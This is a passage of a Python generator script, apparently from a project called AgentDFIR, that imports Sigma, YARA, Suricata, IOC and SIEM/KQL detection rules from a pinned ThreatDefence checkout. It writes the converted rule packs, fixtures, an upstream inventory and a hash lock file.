                          "false_positive_notes": r.get("fp", "Upstream marks the hunt 'test and baseline before alerting'; check the matched records."),
                          "mitre_attack": r["attack"] if r["attack"] in valid_attack else "",
                          "references": [f"{REPO_URL}/blob/{td_commit}/{x.split(':')[0]}" for x in refs]
                          + [f"git-blob:{blobs[x.split(':')[0]]}" for x in refs] + [f"upstream:{x}" for x in refs],
                          "match": m})
        for match, lines in u["fixtures"]:
            if set(match) - set(ids):
                sys.exit(f"{u['unit']}: fixture names a rule outside the unit: {sorted(set(match) - set(ids))}")
            fixtures.append({"unit": u["unit"], "rules": ids, "match": sorted(match), "lines": lines})
        for rid in ids:
            mine = [f for f in fixtures if f["unit"] == u["unit"] and "match" in f]
            if not any(rid in f["match"] for f in mine) or all(rid in f["match"] for f in mine):
                sys.exit(f"{rid}: needs a fixture where it fires and one where it does not")
        for k in u.get("kql", []):
            kq = kql_cases(td, u["unit"], *k)
            if not kq:
                sys.exit(f"{u['unit']}: {k[0]} gave no cases")
            uses.setdefault(KQL_FIXTURES + k[0], {}).setdefault(u["unit"], []).extend(k[1])
            fixtures += kq
    rules.sort(key=lambda r: r["id"])
    pack = {"pack": SIEM_PACK, "version": version,
            "attribution": dict(attribution, notice="Rules ported by hand from ThreatDefence SIEM hunts and analytics (KQL), Zeek scripts, Suricata rules and EVE hunts, under the MIT License. See THIRD_PARTY_NOTICES."),
            "rules": rules}
    return pack, b"".join(dump_line(f) for f in fixtures), uses


def dump_line(obj):
    return (json.dumps(obj, ensure_ascii=True, sort_keys=True) + "\n").encode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--upstream", required=True, type=Path, help="pinned ThreatDefence checkout")
    ap.add_argument("--repo", default=Path("."), type=Path, help="AgentDFIR checkout (output root)")
    ap.add_argument("--today", default=None, help="YYYY-MM-DD used only to count IOCs already past review_by")
    a = ap.parse_args()
    td, repo = a.upstream.resolve(), a.repo.resolve()
    commit = git(td, "rev-parse", "HEAD")
    commit_date = git(td, "log", "-1", "--format=%cs", "HEAD")
    if git(td, "status", "--porcelain"):
        sys.exit("upstream checkout has local changes; pin a clean commit")
    today = a.today or commit_date
    tracked = git(td, "ls-files").splitlines()
    blobs = {p: blob_sha((td / p).read_bytes()) for p in tracked}
    version = f"{commit_date}-{commit[:7]}"
    valid_attack, taken = attack_ids(repo), existing_ids(repo)
    fixtures = {}
    for p in sorted((td / "tests/sigma/fixtures").glob("*.jsonl")):
        fixtures[p.stem] = sum(1 for line in p.read_text(encoding="utf-8").splitlines() if line.strip())

    items, rules, by_sigma_id, corr_docs = {}, [], {}, []
    for p in sigma_files(td):
        rel = p.relative_to(td).as_posix()
        docs = [d for d in yaml.safe_load_all(p.read_text(encoding="utf-8")) if d]
        cls = classify(rel)[0]
        item = {"path": rel, "blob": blobs[rel], "class": cls, "kind": "sigma"}
        items[rel] = item
        if any("correlation" in d for d in docs):
            item["kind"] = "sigma-correlation"
            corr_docs.append((rel, p.stem, docs))
            continue
        doc = docs[0]
        item["sigma_id"] = str(doc.get("id", ""))
        if rel.startswith("retired/"):
            item.update(disposition="excluded", reason="retired upstream")
            continue
        try:
            SigmaRule.from_dict(doc)
            ls = doc.get("logsource") or {}
            key = (ls.get("product"), ls.get("category"), ls.get("service"))
            if key not in SUPPORTED_LOGSOURCES:
                raise Unsupported(f"no AgentDFIR adapter carries logsource {key}")
            sels, cond = convert_detection(doc["detection"])
        except Unsupported as e:
            item.update(disposition="unsupported", reason=str(e))
            continue
        except Exception as e:  # pySigma rejected it
            item.update(disposition="unsupported", reason=f"pySigma: {type(e).__name__}: {e}")
            continue
        rid = "TD_" + snake(p.stem)
        r = rule_json(doc, rid, [rel], commit, blobs, valid_attack)
        r["match"] = {"type": "fields", "logsource": {k: v for k, v in zip(("product", "category", "service"), key) if v},
                      "selections": sels, "condition": cond}
        rules.append(r)
        by_sigma_id[str(doc["id"])] = (rel, doc, r)
        item["rule_id"] = rid
        n = fixtures.get(p.stem, 0)
        item["fixture_events"] = n
        headers = key[1] == "webserver" and any(c["field"] == "cs-headers" for m in sels.values() for cs in m for c in cs)
        if headers:
            item.update(disposition="partial", reason="uses cs-headers, which combined access logs do not record; matches only on sources that log request headers")
        elif n:
            item.update(disposition="supported", reason=f"Sigma subset; {n} upstream fixture events checked against the pySigma oracle")
        else:
            item.update(disposition="partial:untested", reason="Sigma subset; no upstream fixture")

    for rel, stem, docs in corr_docs:
        item = items[rel]
        doc = docs[0]
        item["sigma_id"] = str(doc.get("id", ""))
        c = doc["correlation"]
        base = [by_sigma_id.get(str(x)) for x in c.get("rules", [])]
        if rel.startswith("retired/"):
            item.update(disposition="excluded", reason="retired upstream")
            continue
        if len(base) != 1 or base[0] is None or c.get("type") not in ("event_count", "value_count") or set(c["condition"]) - {"gte", "field"}:
            item.update(disposition="unsupported", reason="correlation shape outside event_count/value_count over one converted rule with gte")
            continue
        brel, _, bjson = base[0]
        rid = "TD_" + snake(stem)
        r = rule_json(doc, rid, [rel, brel], commit, blobs, valid_attack)
        m = dict(bjson["match"])
        m["correlation"] = {"type": c["type"], "group_by": c["group-by"], "timespan": c["timespan"], "gte": c["condition"]["gte"]}
        if "field" in c["condition"]:
            m["correlation"]["field"] = c["condition"]["field"]
        r["match"] = m
        if not r["mitre_attack"]:
            r["mitre_attack"] = bjson["mitre_attack"]
        rules.append(r)
        item.update(rule_id=rid, fixture_events=0, disposition="partial",
                    reason="per-key sliding window in rulepack.Correlator (P0.7 stateful windows); the upstream runner does not evaluate correlations, so it is tested by AgentDFIR unit tests only")

    ids = [r["id"] for r in rules]
    dup = sorted({i for i in ids if ids.count(i) > 1} | (set(ids) & taken))
    if dup:
        sys.exit(f"rule ID collision: {dup}")
    rules.sort(key=lambda r: r["id"])
    lic = (td / "LICENSE").read_text(encoding="utf-8").splitlines()
    copyright_line = next((l for l in lic if l.startswith("Copyright")), "")
    pack = {
        "pack": PACK, "version": version,
        "attribution": {"name": "ThreatDefence agentic-attack-detections", "repository": REPO_URL, "commit": commit,
                        "snapshot_date": commit_date, "license": "MIT", "copyright": copyright_line,
                        "notice": "Rules converted from ThreatDefence Sigma content under the MIT License. See THIRD_PARTY_NOTICES."},
        "rules": rules,
    }
    ioc_pack, ioc_counts = convert_iocs(td, version, today)
    yara_pack, yara_vendored, yara_ids = convert_yara(td, commit, commit_date, blobs, valid_attack, taken | set(ids), copyright_line)
    fw_yara_blobs = {blobs[rel] for rel in yara_ids}
    suri_pack, suri_files, suri_items, suri_counts, suri_fixtures = convert_suricata(td, tracked, blobs, commit, valid_attack, version, pack["attribution"])
    suri_dup = sorted({r["id"] for r in suri_pack["rules"]} & (taken | set(ids)))
    if suri_dup:
        sys.exit(f"rule ID collision: {suri_dup}")
    items.update(suri_items)
    extra_rules, extra_fix, ja4_doc, extra_uses, extra_context = convert_extra(td, tracked, blobs, commit, valid_attack)
    extra_dup = sorted({r["id"] for r in extra_rules} & (taken | set(ids) | {r["id"] for r in suri_pack["rules"]}))
    if extra_dup:
        sys.exit(f"rule ID collision: {extra_dup}")
    suri_pack["rules"] += extra_rules
    siem_pack, siem_fix, siem_uses = convert_siem(td, blobs, commit, valid_attack, version, pack["attribution"])
    siem_dup = sorted({r["id"] for r in siem_pack["rules"]} & (taken | set(ids) | {r["id"] for r in suri_pack["rules"]}))
    if siem_dup:
        sys.exit(f"rule ID collision: {siem_dup}")
    for rel, rids in sorted(extra_uses.items()):
        cls, kind, _, _ = classify(rel)
        items[rel] = {"path": rel, "blob": blobs[rel], "class": cls, "kind": kind, "disposition": "partial",
                      "reason": "hand-ported or read as data into fields rules in rules/threatdefence-network.json (" + ", ".join(rids) + "); the upstream engine is not run",
                      "rule_ids": rids}
        if rel in extra_context:
            items[rel]["context_only"] = dict(sorted(extra_context[rel].items()))
    body_rules, body_fix, body_uses = convert_bodies(td, tracked, blobs, commit, valid_attack)
    body_dup = sorted({r["id"] for r in body_rules} & (taken | set(ids) | {r["id"] for r in suri_pack["rules"]}))
    if body_dup:
        sys.exit(f"rule ID collision: {body_dup}")
    suri_pack["rules"] += body_rules
    for rel, rids in sorted(body_uses.items()):
        cls, kind, _, _ = classify(rel)
        rids = sorted(set(rids) | set(items.get(rel, {}).get("rule_ids", [])))  # a .zeek file the 4d-2b ports read too
        items[rel] = {"path": rel, "blob": blobs[rel], "class": cls, "kind": kind, "disposition": "partial",
                      "reason": "hand-ported or read as data into fields rules in rules/threatdefence-network.json (" + ", ".join(rids) + "); the upstream engine is not run",
                      "rule_ids": rids}
    for rel, units in sorted(siem_uses.items()):
        it = items.get(rel)
        if it is None:
            cls, kind, _, _ = classify(rel)
            it = items[rel] = {"path": rel, "blob": blobs[rel], "class": cls, "kind": kind, "disposition": "partial",
                               "reason": "hand-ported as data into rules in rules/threatdefence-siem.json; the upstream query or engine is not run",
                               "rule_ids": []}
        it["rule_ids"] = sorted(set(it.get("rule_ids", [])) | {r for ids in units.values() for r in ids})
        it["siem_units"] = dict(sorted(units.items()))
        for sid in list(it.get("native_unsupported", {})):  # natives the SIEM pack builds as correlations
            if f"TD_SURI_{sid}_NATIVE" in it["rule_ids"]:
                del it["native_unsupported"][sid]
    for unit, (rel, why) in sorted(SIEM_UNSUPPORTED.items()):
        if rel not in items:
            cls, kind, disp, reason = classify(rel)
            items[rel] = {"path": rel, "blob": blobs[rel], "class": cls, "kind": kind, "disposition": disp, "reason": reason}
        items[rel].setdefault("siem_units_unsupported", {})[unit] = why

    for rel in tracked:
        if rel in items:
            continue
        cls, kind, disp, reason = classify(rel)
        if rel in yara_ids:
            disp, reason = "partial", (f"TD_YARA_* rules ({len(yara_ids[rel])}) in rules/threatdefence-yara.json match imported yara/yr output "
                                       f"that names these rules; AgentDFIR does not scan files. Vendored to {YARA_DIR}/")
        elif kind == "yara" and rel.startswith("generated/") and blobs[rel] in fw_yara_blobs:
            disp, reason = "excluded", "byte-identical copy of a frameworks/*/yara file, which is vendored instead"
        items[rel] = {"path": rel, "blob": blobs[rel], "class": cls, "kind": kind, "disposition": disp, "reason": reason}
        if rel in yara_ids:
            items[rel]["rule_ids"] = yara_ids[rel]
    inv_items = [items[k] for k in sorted(items)]

    def tally(key, sub=None):
        out = {}
        for it in inv_items:
            if sub and not it["kind"].startswith(sub):
                continue
            out[it[key]] = out.get(it[key], 0) + 1
        return dict(sorted(out.items()))

    sig = [it for it in inv_items if it["kind"].startswith("sigma") and it["kind"] != "sigma-fixture"]
    counts = {
        "upstream_files": len(inv_items),
        "by_disposition": tally("disposition"),
        "by_kind": tally("kind"),
        "by_class": tally("class"),
        "sigma": {
            "files": len(sig),
            "correlations": sum(1 for it in sig if it["kind"] == "sigma-correlation"),
            "retired": sum(1 for it in sig if it["path"].startswith("retired/")),
            "by_disposition": dict(sorted({d: sum(1 for it in sig if it["disposition"] == d) for d in {it["disposition"] for it in sig}}.items())),
            "proxy_active": sum(1 for r in rules if r["match"]["logsource"].get("category") == "proxy"),
            "pack_rules": len(rules),
        },
        "iocs": ioc_counts,
        "suricata": suri_counts,
        "network_extra": {"rules": len(extra_rules), "ja4_labels": len(ja4_doc["labels"])},
        "network_body_ports": len(body_rules),
        "siem": {"rules": len(siem_pack["rules"]), "units": len({u for us in siem_uses.values() for u in us}),
                 "units_unsupported": len(SIEM_UNSUPPORTED)},
    }
    inventory = {"upstream": {"repository": REPO_URL, "commit": commit, "commit_date": commit_date},
                 "dispositions": "supported | partial | partial:untested | unsupported | excluded",
                 "counts": counts, "items": inv_items}

    outputs = {
        "rules/threatdefence-sigma.json": dump(pack),
        "rules/threatdefence-yara.json": dump(yara_pack),
        "rules/upstream/threatdefence-iocs.json": dump(ioc_pack),
        "rules/upstream/inventory.json": dump(inventory),
        "rules/" + SURI_PACK + ".json": dump(suri_pack),
        **suri_fixtures,
        EXTRA_FIXTURES: b"".join(dump_line(e) for e in extra_fix),
        JA4_LABELS: dump(ja4_doc),
        PORT_FIXTURES: b"".join(dump_line(e) for e in body_fix),
        "rules/" + SIEM_PACK + ".json": dump(siem_pack),
        SIEM_FIXTURES: siem_fix,
    }
    # The pcaps and captures.jsonl are vendored unchanged as test data under
    # internal/endpoint/testdata/ (pcap reader, JA4 vectors).
    vendored = {p for p in tracked if p.endswith(".pcap")} | {"lab/tls-fingerprints/captures.jsonl"}
    consumed = sorted({it["path"] for it in sig} | {"LICENSE", "iocs/indicators.csv", "exposure/consoles.csv"}
                      | {f"tests/sigma/fixtures/{s}.jsonl" for s in fixtures} | set(yara_ids) | set(suri_items) | vendored | set(extra_uses) | set(body_uses) | set(siem_uses))
    lock = {
        "repository": REPO_URL, "commit": commit, "commit_date": commit_date, "license": "MIT",
        "generator": "tools/sigma-import/generate.py", "generator_version": GENERATOR_VERSION,
        "pysigma_version": metadata.version("pysigma"), "pyyaml_version": metadata.version("pyyaml"),
        "files": [{"path": p, "blob": blobs[p]} for p in consumed],
        "outputs": {k: hashlib.sha256(v).hexdigest() for k, v in sorted(outputs.items())},
    }
    outputs["rules/upstream/threatdefence.lock.json"] = dump(lock)
    # Vendored bytes are the upstream blobs the lock lists under "files".
    outputs.update(suri_files)
    for old in sorted((repo / SURI_DIR).rglob("*.rules")):  # a file dropped upstream goes too
        if old.relative_to(repo).as_posix() not in outputs:
            old.unlink()
    for rel, data in {**outputs, **yara_vendored}.items():
        out = repo / rel
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_bytes(data)
    print(f"{len(rules)} rules, {len(yara_pack['rules'])} YARA rules from {len(yara_vendored)} files, {ioc_counts['converted']} indicators, {len(inv_items)} upstream files inventoried")
    print(f"suricata: {suri_counts['files']} files, {suri_counts['sids']} sids, {suri_counts['rules']} rules, {suri_counts['noalert']} noalert, "
          f"{suri_counts['native']['rules']} native, {suri_counts['native']['unsupported']} not native")


if __name__ == "__main__":
    main()
